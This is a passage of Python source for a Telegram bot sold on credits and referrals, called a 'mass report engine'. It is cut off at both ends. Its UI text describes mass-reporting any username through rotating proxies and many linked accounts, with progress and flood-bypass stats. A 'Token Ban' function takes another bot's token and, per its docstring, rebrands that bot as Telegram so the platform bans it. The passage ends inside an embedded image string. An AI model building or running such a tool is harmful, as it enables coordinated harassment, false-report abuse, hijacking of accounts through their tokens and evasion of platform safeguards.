            not_joined.append(ch)
    return not_joined

def force_join_kb(channels: list[str]) -> InlineKeyboardMarkup:
    rows = [[Btn(text=f"ᴊᴏɪɴ {ch}", url=f"https://t.me/{ch.lstrip('@')}", style="success")] for ch in channels]
    rows.append([Btn(text="✅ ɪ ᴊᴏɪɴᴇᴅ", callback_data="check_join", style="primary")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


# ══════════════════════════════════════════════════════════════
#  UI HELPERS
# ══════════════════════════════════════════════════════════════

async def safe_answer(cb: CallbackQuery, text: str = "", alert: bool = False):
    try:
        await cb.answer(text, show_alert=alert)
    except TelegramBadRequest:
        pass   # already answered or expired
    except TelegramForbiddenError:
        pass   # bot blocked
    except Exception as e:
        print(f"[safe_answer] {type(e).__name__}: {e}")

async def safe_edit(cb: CallbackQuery, text: str, kb=None):
    """
    Edit the callback message. Handles:
    - Media messages (photo/video) → edit_caption instead of edit_text
    - None message (inline mode) → send a new message to the user
    - 'message is not modified' → silently ignored
    - Other TelegramBadRequest → fallback to new message
    """
    if cb.message is None:
        # Inline mode — can't edit, send fresh message
        try:
            await bot.send_message(cb.from_user.id, text, parse_mode="HTML", reply_markup=kb)
        except Exception as e:
            print(f"[safe_edit/inline fallback] {e}")
        return

    # Detect if the message has media (photo, video, animation, document, sticker)
    msg = cb.message
    has_media = bool(
        getattr(msg, "photo", None) or
        getattr(msg, "video", None) or
        getattr(msg, "animation", None) or
        getattr(msg, "document", None) or
        getattr(msg, "sticker", None)
    )

    try:
        if has_media:
            # For media messages, edit the caption
            await msg.edit_caption(caption=text, parse_mode="HTML", reply_markup=kb)
        else:
            await msg.edit_text(text, parse_mode="HTML", reply_markup=kb)
    except TelegramBadRequest as e:
        err_str = str(e).lower()
        if "message is not modified" in err_str:
            # Already up to date — no action needed
            return
        if "there is no text in the message to edit" in err_str or \
           "message can't be edited" in err_str or \
           "message to edit not found" in err_str:
            # Media message or deleted — send a new message as fallback
            try:
                await bot.send_message(cb.from_user.id, text, parse_mode="HTML", reply_markup=kb)
            except Exception as fe:
                print(f"[safe_edit/new-msg fallback] {fe}")
        else:
            print(f"[safe_edit TelegramBadRequest] {e}")
            # Generic fallback
            try:
                await bot.send_message(cb.from_user.id, text, parse_mode="HTML", reply_markup=kb)
            except Exception as fe:
                print(f"[safe_edit/generic fallback] {fe}")
    except TelegramForbiddenError:
        # Bot blocked by user — nothing we can do
        pass
    except Exception as e:
        print(f"[safe_edit] {e}")
        try:
            await bot.send_message(cb.from_user.id, text, parse_mode="HTML", reply_markup=kb)
        except Exception:
            pass



def make_bar(success: int, failed: int, width: int = 10) -> str:
    total  = success + failed
    filled = round((success / total) * width) if total else 0
    return "▓" * filled + "░" * (width - filled)





# ══════════════════════════════════════════════════════════════
#  PREMIUM UI STRINGS  (small caps headings + bold)
# ══════════════════════════════════════════════════════════════

def START_TEXT(name: str = "User") -> str:
    return (
        f"<b>☠️ {sc('SOONBAN')}  —  {sc('MASS REPORT ENGINE')}</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"👋 {sc('Welcome back,')}" + f" <b>{name}</b>\n\n"
        f"<i>{sc('The most powerful Telegram reporting tool.')}\n"
        f"{sc('Auto-proxied · Multi-threaded · Credit based.')}</i>\n\n"
        "─────────────────────────\n"
        f"☠️  <b>{sc('Report')}</b>  —  {sc('Mass-report any username via 30+ proxy sources')}\n"
        f"🤖  <b>{sc('Token Ban')}</b>  —  {sc('Instantly ban any bot using its own token')}\n"
        "─────────────────────────\n\n"
        f"👇 <b>{sc('Choose an option:')}</b>"
    )

def PROFILE_TEXT(uid, name, credits, referrals, reports, unlocked, cpr) -> str:
    status = f"✅ <b>{sc('Unlocked')}</b>" if unlocked else f"🔒 <b>{sc('Locked')}</b>"
    return (
        f"👤 <b>{sc('PROFILE')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"🆔  <b>{sc('User ID')}</b>  »  <code>{uid}</code>\n"
        f"👋  <b>{sc('Name')}</b>     »  {name}\n\n"
        "─────────────────────────\n"
        f"💳  <b>{sc('Credits')}</b>   »  <code>{credits}</code>\n"
        f"👥  <b>{sc('Referrals')}</b> »  <code>{referrals}</code>\n"
        f"📨  <b>{sc('Reports')}</b>   »  <code>{reports}</code>\n"
        f"🔓  <b>{sc('Status')}</b>    »  {status}\n"
        "─────────────────────────\n\n"
        f"💰 <i>{sc('Cost per report:')} <b>{cpr} credits</b></i>\n"
        f"💬 <i>{sc('Admin:')} {ADMIN_USERNAME}</i>"
    )

def REFER_TEXT(uid, done, needed, credits, ref_link) -> str:
    filled = min(done, needed)
    bar_filled = "🟩" * filled
    bar_empty  = "⬛" * (needed - filled)
    pct = int((done / needed * 100)) if needed else 100
    return (
        f"👥 <b>{sc('REFERRAL SYSTEM')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"📊 <b>{sc('Progress')}</b>\n"
        f"{bar_filled}{bar_empty}  <code>{done}/{needed}</code> — <b>{pct}%</b>\n\n"
        "─────────────────────────\n"
        f"✅  <b>{sc('Done')}</b>      »  <code>{done}</code>\n"
        f"🎯  <b>{sc('Required')}</b>  »  <code>{needed}</code>\n"
        f"💳  <b>{sc('Credits')}</b>   »  <code>{credits}</code>\n"
        "─────────────────────────\n\n"
        f"💡 <i>{sc('Per referral')} = <b>+1 credit</b></i>\n\n"
        f"🔗 <b>{sc('Your Link:')}</b>\n"
        f"<code>{ref_link}</code>"
    )

def LIVE_TEXT(s: dict, credits: int, cpr: int) -> str:
    succ       = s.get("success",    0)
    fail       = s.get("failed",     0)
    timeouts   = s.get("overloaded", 0)   # proxy timeouts — renamed from overloaded
    total      = succ + fail
    initial_credits = s.get("initial_credits", 0)
    max_possible    = (initial_credits // cpr) if (cpr and initial_credits > 0) else max(total, 1)
    width  = 10
    filled = min(round((succ / max_possible) * width), width) if max_possible else 0
    pct    = min(round((succ / max_possible) * 100), 100) if max_possible else 0
    bar    = "🟥" * filled + "⬛" * (width - filled)
    running     = s.get("running", False)
    status_line = f"🟢 <b>{sc('RUNNING')}</b>" if running else f"🔴 <b>{sc('STOPPED')}</b>"
    uname        = s.get("username", "?")
    credits_left = credits // cpr if cpr else 0
    flood_count  = s.get("flood_count", 0)
    proxy_fills  = s.get("proxy_flood_fills", 0)

    # ── flood fallback indicator ──────────────────────────────
    if flood_count:
        flood_line = (
            f"🔄  <b>{sc('Flood→Proxy')}</b> »  "
            f"<code>{flood_count}</code> {sc('flooded')}  "
            f"<i>({proxy_fills} {sc('saved by proxy')})</i>\n"
        )
    else:
        flood_line = ""
    # ──────────────────────────────────────────────────────────

    # ── per-account block (no phone numbers shown — privacy) ──────────────────
    acc_stats = s.get("account_stats", {})
    if acc_stats:
        total_accs  = len(acc_stats)
        sent_accs   = sum(1 for v in acc_stats.values() if v == "✅")
        fail_accs   = sum(1 for v in acc_stats.values() if v == "❌")
        flood_accs  = sum(1 for v in acc_stats.values() if "⏱" in v)
        pend_accs   = sum(1 for v in acc_stats.values() if v == "⏳")
        # one icon per account, no numbers
        icons_row = "  " + "  ".join(icon for icon in acc_stats.values())
        acc_block = (
            f"\n─────────────────────────\n"
            f"📱 <b>{sc('ACCOUNTS')}</b>  »  "
            f"<code>{total_accs}</code> {sc('linked')}  "
            f"✅<code>{sent_accs}</code>  ❌<code>{fail_accs}</code>  "
            f"⏱<code>{flood_accs}</code>  ⏳<code>{pend_accs}</code>\n"
            f"{icons_row}\n"
        )
    else:
        acc_block = ""
    # ──────────────────────────────────────────────────────────

    # proxy loading status line
    proxy_total   = s.get("proxy_total", 0)
    proxies_loading = s.get("proxies_loading", False)
    if proxies_loading:
        proxy_line = f"🌐  <b>{sc('Proxies')}</b>   »  <i>{sc('loading...')}</i>\n"
    elif proxy_total > 0:
        proxy_line = f"🌐  <b>{sc('Proxies')}</b>   »  <code>{proxy_total}</code> {sc('loaded — all firing')}\n"
    else:
        proxy_line = ""

    return (
        f"💀 <b>{sc('LIVE REPORT STATUS')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"🎯  <b>{sc('Target')}</b>   »  <code>@{uname}</code>\n"
        f"📡  <b>{sc('Status')}</b>   »  {status_line}\n"
        f"{proxy_line}"
        "\n─────────────────────────\n"
        f"✅  <b>{sc('Success')}</b>  »  <code>{succ}</code>\n"
        f"❌  <b>{sc('Failed')}</b>   »  <code>{fail}</code>\n"
        f"⏱  <b>{sc('Timeouts')}</b> »  <code>{timeouts}</code>  "
        f"<i>({sc('proxy slow/dead — normal hai')})</i>\n"
        f"{flood_line}"
        f"📨  <b>{sc('Total')}</b>    »  <code>{total}</code>\n"
        f"💳  <b>{sc('Credits')}</b>  »  <code>{credits}</code>\n"
        "─────────────────────────\n\n"
        f"<b>{sc('Progress')}</b>\n"
        f"{bar}  <b>{pct}%</b>\n\n"
        f"⚡ <i>~{credits_left} {sc('more reports possible')}</i>"
        f"{acc_block}"
    )

def HELP_TEXT(cpr, ref_req) -> str:
    return (
        f"❓ <b>{sc('HOW TO USE')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"<b>{sc('STEP 1')} —</b> {sc('Invite friends to unlock')}\n"
        f"<b>{sc('STEP 2')} —</b> {sc('Earn credits via referrals')}\n"
        f"<b>{sc('STEP 3')} —</b> {sc('Press')} <b>☠️ {sc('Report')}</b>, {sc('send username')}\n"
        f"<b>{sc('STEP 4')} —</b> {sc('Watch live progress bar')}\n"
        f"<b>{sc('STEP 5')} —</b> {sc('Stop anytime with')} <b>⏹ {sc('Stop')}</b>\n\n"
        "─────────────────────────\n"
        f"💳  <b>{sc('Credits/Report')}</b>  »  <code>{cpr}</code>\n"
        f"👥  <b>{sc('Min Referrals')}</b>   »  <code>{ref_req}</code>\n"
        f"🔗  <b>{sc('Per Referral')}</b>    »  <code>+1 credit</code>\n"
        "─────────────────────────\n\n"
        f"📢  {sc('Updates:')} {SUPPORT_CHANNEL}\n"
        f"💬  {sc('Support:')} {ADMIN_USERNAME}"
    )

def ADMIN_PANEL_TEXT(users, reports, sessions_active, cpr, ctb, ref_req, channels, protected,
                     cd_on=False, cd_secs=3600, dl_on=False, dl_cnt=10,
                     proxy_en=None, banned_cnt=0, premium_cnt=0,
                     daily_claim_on=True, daily_claim_cr=3) -> str:
    ch_list    = "  " + "\n  ".join(channels) if channels else f"  <i>{sc('None')}</i>"
    prot_list  = "  " + "\n  ".join(protected) if protected else f"  <i>{sc('None')}</i>"
    pe         = proxy_en or {"http": True, "socks4": True, "socks5": True}
    def _s(v): return "✅" if v else "❌"
    return (
        f"🔧 <b>{sc('ADMIN PANEL')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"📊 <b>{sc('BOT STATISTICS')}</b>\n"
        f"👥  <b>{sc('Total Users')}</b>    »  <code>{users}</code>\n"
        f"📨  <b>{sc('Total Reports')}</b>  »  <code>{reports}</code>\n"
        f"🧵  <b>{sc('Live Sessions')}</b>  »  <code>{sessions_active}</code>\n"
        f"🚫  <b>{sc('Banned Users')}</b>   »  <code>{banned_cnt}</code>\n"
        f"💎  <b>{sc('Premium Users')}</b>  »  <code>{premium_cnt}</code>\n\n"
        "─────────────────────────\n"
        f"⚙️ <b>{sc('SETTINGS')}</b>\n"
        f"💳  <b>{sc('Credits/Report')}</b>   »  <code>{cpr}</code>\n"
        f"🤖  <b>{sc('Credits/TokenBan')}</b>  »  <code>{ctb}</code>\n"
        f"👥  <b>{sc('Min Referrals')}</b>    »  <code>{ref_req}</code>\n"
        f"⏱  <b>{sc('Cooldown')}</b>          »  {_s(cd_on)} <code>{cd_secs}s</code>\n"
        f"📅  <b>{sc('Daily Limit')}</b>       »  {_s(dl_on)} <code>{dl_cnt}/day</code>\n"
        f"🎁  <b>{sc('Daily Claim')}</b>       »  {_s(daily_claim_on)} <code>{daily_claim_cr} cr (premium)</code>\n\n"
        "─────────────────────────\n"
        f"🌐 <b>{sc('PROXY SOURCES')}</b>\n"
        f"   HTTP {_s(pe.get('http',True))}  SOCKS4 {_s(pe.get('socks4',True))}  SOCKS5 {_s(pe.get('socks5',True))}\n\n"
        "─────────────────────────\n"
        f"📌 <b>{sc('FORCE CHANNELS')}</b>\n"
        f"{ch_list}\n\n"
        "─────────────────────────\n"
        f"🛡 <b>{sc('PROTECTED TARGETS')}</b>\n"
        f"{prot_list}\n"
        "─────────────────────────\n\n"
        f"👇 <i>{sc('Select action:')}</i>"
    )

def BUY_CREDITS_TEXT() -> str:
    return (
        f"💳 <b>{sc('BUY CREDITS')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"{sc('Credits khareedne ke liye admin')}\n"
        f"{sc('se directly contact karo.')}\n\n"
        "─────────────────────────\n"
        f"💬  <b>{sc('Admin')}</b>    »  {ADMIN_USERNAME}\n"
        f"📢  <b>{sc('Channel')}</b>  »  {SUPPORT_CHANNEL}\n"
        "─────────────────────────\n\n"
        f"⚡ <i>{sc('Fast response guaranteed')}</i>"
    )

def LEADERBOARD_TEXT(entries: list[tuple]) -> str:
    medals = ["🥇", "🥈", "🥉", "4️⃣", "5️⃣", "6️⃣", "7️⃣", "8️⃣", "9️⃣", "🔟"]
    lines  = []
    for i, (name, referrals, reports) in enumerate(entries):
        m = medals[i] if i < len(medals) else f"{i+1}."
        lines.append(f"{m}  <b>{name}</b>  —  👥 <code>{referrals}</code> refs  |  📨 <code>{reports}</code> reports")
    board = "\n".join(lines) if lines else f"<i>{sc('No data yet.')}</i>"
    return (
        f"🏆 <b>{sc('LEADERBOARD')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"📊 <b>{sc('Top users by referrals:')}</b>\n\n"
        f"{board}\n\n"
        "─────────────────────────\n"
        f"<i>{sc('Refer more friends to climb the board!')}</i>"
    )

def DAILY_BONUS_TEXT(user: dict) -> str:
    streak  = user.get("streak", 0)
    days_to = 7 - (streak % 7) if streak % 7 != 0 else 7
    return (
        f"🎁 <b>{sc('DAILY BONUS')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"🔥  <b>{sc('Current Streak')}</b>  »  <code>{streak}</code> days\n"
        f"⏳  <b>{sc('Next 7-day bonus in')}</b>  »  <code>{days_to}</code> days\n\n"
        "─────────────────────────\n"
        f"💳 <b>+1 credit</b> {sc('every 24 hours')}\n"
        f"⭐ <b>+5 bonus</b> {sc('on 7-day streak')}\n"
        "─────────────────────────\n\n"
        f"👇 <b>{sc('Claim your free credit:')}</b>"
    )

def PROMO_TEXT() -> str:
    return (
        f"🎟 <b>{sc('REDEEM CODE')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"{sc('Enter your redeem code below.')}\n"
        f"{sc('Codes are given by admin in the channel.')}\n\n"
        "─────────────────────────\n"
        f"💬  <b>{sc('Admin')}</b>    »  {ADMIN_USERNAME}\n"
        f"📢  <b>{sc('Channel')}</b>  »  {SUPPORT_CHANNEL}\n"
        "─────────────────────────\n\n"
        f"🎁 <i>{sc('Giveaways channel pe announce hote hain')}</i>"
    )


def TOKEN_BAN_TEXT(ctb: int, credits: int) -> str:
    return (
        f"🤖 <b>{sc('BOT TOKEN TO BAN')}</b>\n"
        "┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"{sc('Target bot ka token paste karo.')}\n"
        f"{sc('Bot ka naam + pic change ho jaayega')}\n"
        f"{sc('aur Telegram use ban kar dega.')}\n\n"
        "─────────────────────────\n"
        f"💳  <b>{sc('Cost')}</b>     »  <code>{ctb} credits</code>\n"
        f"💰  <b>{sc('Balance')}</b>  »  <code>{credits}</code>\n"
        "─────────────────────────\n\n"
        f"🔑 <b>{sc('Bot token bhejo:')}</b>\n"
        f"<code>1234567890:AAExampleToken...</code>"
    )

async def do_token_ban_async(token: str, our_bot_username: str = "YourBot") -> dict:
    """
    Botban.py logic — exact replica:
    1. getMe to verify token + get username
    2. setMyName  -> Telegram-branded name
    3. setMyProfilePhoto -> telegram.jpg (embedded, exact botban.py method)
    4. setMyDescription + setMyShortDescription -> Ban By @our_bot_username
    """
    import io as _io_local
    import random as _rnd
    import base64 as _b64_local

    # embedded telegram.jpg (from zip)
    _LOGO_B64 = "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